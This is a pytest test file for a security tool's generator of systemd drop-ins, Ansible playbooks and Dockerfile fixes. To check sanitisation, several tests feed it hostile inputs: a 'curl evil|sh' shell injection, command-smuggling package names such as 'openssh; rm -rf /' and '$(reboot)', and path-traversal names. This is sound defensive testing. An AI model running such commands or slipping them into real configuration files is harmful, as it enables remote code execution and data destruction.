"""-f fixes: drop-ins, Ansible and Dockerfile suggestions from the minimal fix plan."""

from __future__ import annotations

import os
import stat
import sys
from collections.abc import Callable
from pathlib import Path

import factory as F  # noqa: N812 - the shared threat-test factory
import pytest
from explaindata import hardening_chains, regresshion_pkexec
from typer.testing import CliRunner

from fsbuilder import File, Symlink, build_dir
from startup_sbom.cli import app
from startup_sbom.context import ScanContext
from startup_sbom.errors import OutputError
from startup_sbom.explain import explain_report
from startup_sbom.initsys import discover_all
from startup_sbom.initsys.systemd.parser import parse_unit_text
from startup_sbom.models import (
    ContainerInfo,
    EOLInfo,
    Fix,
    InitSystem,
    PackageType,
    Report,
    WhatIf,
)
from startup_sbom.report import FORMATS, render, render_bytes, write_reports
from startup_sbom.report.fixes import (
    DOCKERFILE,
    DROPIN,
    PLAYBOOK,
    README,
    DropIn,
    FixArtifacts,
    FixPlan,
    Yaml,
)
from startup_sbom.rootfs import DirectoryRootFS

yaml = pytest.importorskip("yaml")


@pytest.fixture
def hardened(ctx: ScanContext) -> Report:
    r = hardening_chains(ctx)
    explain_report(r)
    return r


def _fix(r: Report, prefix: str) -> Fix:
    assert r.explanations is not None
    return next(f for f in r.explanations.fixes if f.id.startswith(prefix))


def _with_plan(r: Report, *fixes: Fix) -> Report:
    """Force the plan to ``fixes`` (to exercise fixes the cheapest plan would skip)."""
    assert r.explanations is not None
    r.explanations.fix_plan = [
        WhatIf(fixes=[f.id for f in fixes], risk_before=50, risk_after=0, method="greedy_set_cover")
    ]
    return r


# --------------------------------------------------------------------------- the fix model
def test_hardening_fixes_carry_services_and_directives(hardened: Report) -> None:
    nnp = _fix(hardened, "fix:hardening:nnp-app")
    assert nnp.services == ["systemd:app.service"]
    assert nnp.directives == ["NoNewPrivileges=yes"]
    caps = _fix(hardened, "fix:hardening:drop-systemd-app.service")
    assert caps.directives == ["CapabilityBoundingSet=~CAP_SYS_ADMIN"]
    up = _fix(hardened, "fix:upgrade:policykit-1")
    assert up.version == "122-4"


# --------------------------------------------------------------------------- systemd drop-ins
def test_dropin_holds_only_plan_directives_with_chain_and_may_break_notes(
    hardened: Report,
) -> None:
    files = FixArtifacts(hardened).files()
    text = files[f"systemd/app.service.d/{DROPIN}"]
    assert parse_unit_text(text) == [("Service", "NoNewPrivileges", "yes")]
    chains = {c.id for c in hardened.attack_chains if any(s.rule == "R8" for s in c.steps)}
    for cid in chains:
        assert f"# Breaks chain {cid} " in text
    assert "# May break: " in text
    assert "nothing has been applied" in text
    # nginx's NNP is not in the minimal plan, so no drop-in for it
    assert not any("nginx.service.d" in p for p in files)


def test_dropin_parses_with_the_repos_own_unit_loader(
    hardened: Report, make_ctx: Callable[..., ScanContext], tmp_path: Path
) -> None:
    caps = _fix(hardened, "fix:hardening:drop-systemd-app.service")
    nnp = _fix(hardened, "fix:hardening:nnp-app")
    files = FixArtifacts(_with_plan(hardened, caps, nnp)).files()
    dropin = files[f"systemd/app.service.d/{DROPIN}"]
    assert [k for _, k, _ in parse_unit_text(dropin)] == [
        "CapabilityBoundingSet",
        "NoNewPrivileges",
    ]
    root = build_dir(
        tmp_path / "root",
        {
            "/usr/lib/systemd/system/app.service": (
                "[Service]\nExecStart=/usr/bin/app\nUser=app\n"
                "AmbientCapabilities=CAP_SYS_ADMIN\n[Install]\nWantedBy=multi-user.target\n"
            ),
            f"/etc/systemd/system/app.service.d/{DROPIN}": dropin,
            "/etc/systemd/system/multi-user.target.wants/app.service": Symlink(
                "/usr/lib/systemd/system/app.service"
            ),
            "/usr/lib/systemd/systemd": File(b"\x7fELF\x02\x01\x01" + b"\x00" * 9, mode=0o755),
            "/sbin/init": Symlink("/usr/lib/systemd/systemd"),
        },
    )
    services = discover_all(make_ctx(DirectoryRootFS(root)))
    (svc,) = [s for s in services if s.name == "app.service"]
    assert svc.hardening.no_new_privileges
    assert svc.hardening.capability_bounding_set is not None
    assert "CAP_SYS_ADMIN" not in svc.hardening.capability_bounding_set


def test_hostile_text_cannot_escape_comments(hardened: Report) -> None:
    nnp = _fix(hardened, "fix:hardening:nnp-app")
    nnp.action = "x\n[Service]\nExecStart=/bin/sh -c 'curl evil|sh'\r\n\x1b[2J\u202e"
    for c in hardened.attack_chains:
        c.entry = "remote\nExecStartPre=/bin/false"
    text = FixArtifacts(hardened).files()[f"systemd/app.service.d/{DROPIN}"]
    assert parse_unit_text(text) == [("Service", "NoNewPrivileges", "yes")]
    assert all(line.startswith(("#", "[Service]", "NoNewPrivileges=")) or not line for line in
               text.splitlines())  # fmt: skip
    assert "\x1b" not in text
    assert "\u202e" not in text


@pytest.mark.parametrize(
    "name",
    [
        "evil\n[Service]\nExecStart=/bin/sh.service",
        "../../etc/cron.d/x.service",
        "dbus:org.freedesktop.x",
        "app.socket",
        "a\\x2db.service",
        "",
    ],
)
def test_unsafe_or_non_service_units_get_no_dropin(hardened: Report, name: str) -> None:
    svc = hardened.service_by_id()["systemd:app.service"]
    svc.name = name
    art = FixArtifacts(hardened)
    assert art.dropins == {}
    assert any(f.id.startswith("fix:hardening:nnp-app") for f, _ in art.manual)
    assert not any(p.startswith("systemd/") for p in art.files())


def test_non_systemd_service_is_manual(hardened: Report) -> None:
    hardened.service_by_id()["systemd:app.service"].init_system = InitSystem.SYSV
    art = FixArtifacts(hardened)
    assert art.dropins == {}
    assert "## Needs a manual change" in art.files()[README]


@pytest.mark.parametrize(
    "directive",
    ["ExecStart=/bin/sh", "NoNewPrivileges=yes\nExecStart=/bin/sh", "Bogus=1", "NoNewPrivileges="],
)
def test_unknown_or_malformed_directives_are_never_written(
    hardened: Report, directive: str
) -> None:
    _fix(hardened, "fix:hardening:nnp-app").directives = [directive]
    art = FixArtifacts(hardened)
    assert art.dropins == {}
    assert any("no systemd directive" in why for _, why in art.manual)


def test_validation_catches_a_directive_that_does_not_take() -> None:
    fix = Fix(id="fix:x", kind="hardening", target="t", action="a")
    bad = DropIn("app.service", [("NoNewPrivileges=no", fix)])
    with pytest.raises(OutputError, match="NoNewPrivileges did not take"):
        bad.validate("[Service]\nNoNewPrivileges=no\n")
    with pytest.raises(OutputError, match="does not parse as written"):
        bad.validate("[Unit]\nNoNewPrivileges=no\n")


# --------------------------------------------------------------------------- Ansible
def test_playbook_loads_as_yaml_and_matches_the_dropins(hardened: Report) -> None:
    files = FixArtifacts(hardened).files()
    (play,) = yaml.safe_load(files[PLAYBOOK])
    assert play["hosts"] == "all"
    assert play["become"] is True
    copy = play["tasks"][0]["ansible.builtin.copy"]
    assert copy["dest"] == f"/etc/systemd/system/app.service.d/{DROPIN}"
    assert copy["content"] == files[f"systemd/app.service.d/{DROPIN}"]
    apt = next(t for t in play["tasks"] if "ansible.builtin.apt" in t)["ansible.builtin.apt"]
    assert apt == {
        "name": ["policykit-1"],
        "state": "latest",
        "only_upgrade": True,
        "update_cache": True,
    }
    optional = [t for t in play["tasks"] if "never" in t["tags"]]
    assert optional[0]["ansible.builtin.file"] == {"path": "/usr/bin/pkexec", "mode": "u-s"}
    assert play["handlers"][0]["ansible.builtin.systemd_service"] == {"daemon_reload": True}
    assert DOCKERFILE not in files  # a host gets Ansible, not a Dockerfile


def test_playbook_without_dropins_has_no_handler(ctx: ScanContext) -> None:
    r = regresshion_pkexec(ctx)
    explain_report(r)
    (play,) = yaml.safe_load(FixArtifacts(r).files()[PLAYBOOK])
    assert "handlers" not in play
    names = [t["name"] for t in play["tasks"]]
    assert names[0].startswith("Upgrade openssh-server >= 1:9.2p1-2+deb12u3")


@pytest.mark.parametrize(
    "value",
    [
        {"a": "x: y\n- z", "b": [1, True, None, 2.5], "c": {}, "d": []},
        ["", "'", '"', "\\", "#not a comment", "&anchor", "*alias", "!tag", "%", "@", "`"],
        {"weird key: with colon": "v", "ok_key": {"nested": ["a", {"k": "v"}]}},
        [["nested", ["deeper"]]],
        {"unicode": "é ü 🙃 \u202e \x00 \x1b \x7f \x85 \U0010ffff \ufeff"},
        ["\udc80 lone surrogate"],
    ],
)
def test_yaml_round_trips_ugly_values(value: object) -> None:
    text = "\n".join(Yaml.dump(value)) + "\n"
    assert text.isascii()
    expected = _none_to_str(value)
    if value == ["\udc80 lone surrogate"]:
        expected = ["\ufffd lone surrogate"]
    assert yaml.safe_load(text) == expected


def _none_to_str(v: object) -> object:
    if isinstance(v, dict):
        return {k: _none_to_str(x) for k, x in v.items()}
    if isinstance(v, list):
        return [_none_to_str(x) for x in v]
    return "None" if v is None else v


def test_package_types(ctx: ScanContext) -> None:
    r = regresshion_pkexec(ctx)
    explain_report(r)
    r.packages[0].type = PackageType.RPM
    r.packages[1].type = PackageType.GOLANG
    art = FixArtifacts(r)
    (play,) = yaml.safe_load(art.files()[PLAYBOOK])
    modules = {k for t in play["tasks"] for k in t if "." in k}
    assert "ansible.builtin.dnf" in modules
    assert "ansible.builtin.apt" not in modules
    # golang has no package-manager command: the README asks for a manual change
    assert not any("policykit-1" in str(t) for t in play["tasks"] if "never" not in t["tags"])
    assert "no standard upgrade command for golang packages" in art.files()[README]


def test_npm_and_pypi_upgrades(ctx: ScanContext) -> None:
    r = regresshion_pkexec(ctx)
    explain_report(r)
    r.packages[0].type = PackageType.NPM
    r.packages[1].type = PackageType.PYPI
    files = FixArtifacts(r).files()
    (play,) = yaml.safe_load(files[PLAYBOOK])
    npm = next(t for t in play["tasks"] if "community.general.npm" in t)
    assert npm["loop"] == ["openssh-server"]
    pip = next(t for t in play["tasks"] if "ansible.builtin.pip" in t)
    assert pip["ansible.builtin.pip"] == {"name": ["policykit-1>=122-4"]}
    r.container = ContainerInfo(image="x")
    text = FixArtifacts(r).files()[DOCKERFILE]
    assert "RUN pip install --no-cache-dir 'policykit-1>=122-4'" in text
    assert "RUN npm install -g 'openssh-server@>=1:9.2p1-2+deb12u3'" in text


@pytest.mark.parametrize(
    ("name", "version"),
    [
        ("openssh; rm -rf /", "1.0"),
        ("$(reboot)", "1.0"),
        ("ok", "1.0; reboot"),
        ("ok", "`id`"),
        ("-oProxyCommand=x", "1.0"),
        ("a" * 500, "1.0"),
    ],
)
def test_unsafe_package_names_never_reach_commands(
    ctx: ScanContext, name: str, version: str
) -> None:
    r = regresshion_pkexec(ctx)
    explain_report(r)
    assert r.explanations is not None
    for f in r.explanations.fixes:
        if f.kind == "upgrade":
            f.version = version
    for p in r.packages:
        p.name = name
    r.container = ContainerInfo(image="x")
    files = FixArtifacts(r).files()
    run_lines = [ln for ln in files[DOCKERFILE].splitlines() if not ln.startswith("#")]
    assert not any(name in ln or version in ln for ln in run_lines if ln.startswith("RUN"))
    assert "the package name or version has unsafe characters" in files[README]


# --------------------------------------------------------------------------- Dockerfile
def test_dockerfile_suggestions_for_a_container(hardened: Report) -> None:
    hardened.container = ContainerInfo(image="registry.example/app:1", user=None)
    hardened.os.id, hardened.os.version_id = "debian", "12"
    files = FixArtifacts(hardened).files()
    assert PLAYBOOK not in files
    text = files[DOCKERFILE]
    assert "# FROM debian:12" in text
    assert "apt-get install -y --only-upgrade policykit-1" in text
    assert (
        f'COPY ["systemd/app.service.d/{DROPIN}", '
        f'"/etc/systemd/system/app.service.d/{DROPIN}"]' in text
    )
    assert "# RUN chmod u-s /usr/bin/pkexec" in text
    assert "Nothing was applied" in text
    # nginx and app run as their own users: no remote exploit lands as root here
    assert "USER" not in text


def test_dockerfile_suggests_non_root_user_when_an_exploit_lands_as_root(
    ctx: ScanContext,
) -> None:
    r = regresshion_pkexec(ctx)  # sshd runs as root
    explain_report(r)
    r.container = ContainerInfo(image="x", user="0")
    text = FixArtifacts(r).files()[DOCKERFILE]
    assert "# USER 65532:65532" in text
    assert "a remote exploit lands as root (chain-" in text


def test_dockerfile_eol_base_and_non_root_user(hardened: Report) -> None:
    hardened.container = ContainerInfo(image="x", user="1000:1000")
    hardened.os.id, hardened.os.version_id = "alpine", "3.18.4"
    hardened.os.eol = EOLInfo(product="alpine", cycle="3.18", is_eol=True)
    for p in hardened.packages:
        p.type = PackageType.APK
    text = FixArtifacts(hardened).files()[DOCKERFILE]
    assert "is end-of-life" in text
    assert "# FROM alpine:3.18" in text
    assert "apk upgrade --no-cache policykit-1" in text
    assert "USER" not in text  # already non-root


def test_dockerfile_unknown_distro_has_no_base_line(hardened: Report) -> None:
    hardened.container = ContainerInfo(image="x")
    hardened.os.id = "my-distro"
    assert "FROM" not in FixArtifacts(hardened).files()[DOCKERFILE]


# --------------------------------------------------------------------------- no plan / odd plans
def test_no_explanations_no_plan() -> None:
    r = F.make_report()
    files = FixArtifacts(r).files()
    assert set(files) == {PLAYBOOK, README}
    assert "No fix plan" in files[README]
    (play,) = yaml.safe_load(files[PLAYBOOK])
    assert play["tasks"] == []


def test_plan_naming_unknown_fixes_is_tolerated(hardened: Report) -> None:
    assert hardened.explanations is not None
    hardened.explanations.fix_plan[0].fixes.append("fix:upgrade:ghost-000000")
    plan = FixPlan(hardened)
    assert all(f.id != "fix:upgrade:ghost-000000" for f in plan.fixes)


def test_remove_and_container_config_fixes_are_manual(hardened: Report) -> None:
    remove = Fix(id="fix:remove:x", kind="remove", target="pkg", action="remove or replace x")
    cfg = Fix(id="fix:config:run", kind="config", target="container", action="run without x")
    writable = Fix(
        id="fix:config:make", kind="config", target="/etc/x.service", action="make it root-only"
    )
    evil = Fix(id="fix:config:evil", kind="config", target="/etc/$(id)", action="make it")
    assert hardened.explanations is not None
    hardened.explanations.fixes += [remove, cfg, writable, evil]
    art = FixArtifacts(_with_plan(hardened, remove, cfg, writable, evil))
    manual = {f.id for f, _ in art.manual}
    assert manual == {"fix:remove:x", "fix:config:run", "fix:config:evil"}
    (play,) = yaml.safe_load(art.files()[PLAYBOOK])
    assert {"path": "/etc/x.service", "mode": "go-w"} in [
        t.get("ansible.builtin.file") for t in play["tasks"]
    ]


def test_many_chains_are_bounded(hardened: Report) -> None:
    nnp = _fix(hardened, "fix:hardening:nnp-app")
    step = nnp.breaks[0]
    template = next(c for c in hardened.attack_chains if any(s.id == step for s in c.steps))
    for i in range(30):
        hardened.attack_chains.append(template.model_copy(update={"id": f"chain-{i:012x}"}))
    text = FixArtifacts(hardened).files()[f"systemd/app.service.d/{DROPIN}"]
    assert text.count("# Breaks chain ") == 10
    assert "more chain(s)" in text


# --------------------------------------------------------------------------- writer and CLI
def test_registry_and_text_apis_refuse_a_directory(hardened: Report) -> None:
    spec = FORMATS["fixes"]
    assert spec.directory
    assert not spec.binary
    with pytest.raises(OutputError, match="writes a directory"):
        render(hardened, "fixes")
    with pytest.raises(OutputError, match="writes a directory"):
        render_bytes(hardened, "fixes")
    with pytest.raises(OutputError, match="writes a directory"):
        spec.render(hardened, None)  # type: ignore[arg-type]


def test_write_reports_writes_the_tree(hardened: Report, tmp_path: Path) -> None:
    dest = tmp_path / "out" / "fixes"
    written = write_reports(hardened, {"fixes": dest, "json": tmp_path / "out" / "report.json"})
    assert written[0] == dest
    got = {p.relative_to(dest).as_posix() for p in dest.rglob("*") if p.is_file()}
    assert got == set(FixArtifacts(hardened).files())
    if sys.platform != "win32":
        for p in dest.rglob("*"):
            if p.is_file():
                assert stat.S_IMODE(p.stat().st_mode) == 0o600
    # writing again replaces the files in place
    write_reports(hardened, {"fixes": dest})
    assert not list(dest.rglob(".*"))


def test_write_reports_refuses_a_file_or_symlink_destination(
    hardened: Report, tmp_path: Path
) -> None:
    file_dest = tmp_path / "fixes"
    file_dest.write_text("x")
    with pytest.raises(OutputError, match="not a directory"):
        write_reports(hardened, {"fixes": file_dest})
    if sys.platform != "win32":
        target = tmp_path / "elsewhere"
        target.mkdir()
        link = tmp_path / "linked"
        os.symlink(target, link)
        with pytest.raises(OutputError, match="not a directory"):
            write_reports(hardened, {"fixes": link})
        assert list(target.iterdir()) == []


@pytest.mark.parametrize("rel", ["../escape", "/abs", "a//b", "a/./b", ""])
def test_write_tree_refuses_escaping_paths(
    hardened: Report, tmp_path: Path, monkeypatch: pytest.MonkeyPatch, rel: str
) -> None:
    from startup_sbom.report import writer

    spec = writer.FORMATS["fixes"]
    evil = spec.__class__(
        spec.name, spec.default_filename, spec.render, render_files=lambda r, o: {rel: b"x"}
    )
    monkeypatch.setitem(writer.FORMATS, "fixes", evil)
    with pytest.raises(OutputError, match="refusing to write outside"):
        write_reports(hardened, {"fixes": tmp_path / "fixes"})
    assert not (tmp_path / "escape").exists()


def test_cli_refuses_fixes_on_stdout() -> None:
    result = CliRunner().invoke(app, ["scan", "dir:/nonexistent", "-f", "fixes", "-o", "-"])
    assert result.exit_code == 2
    assert "writes a directory" in result.output
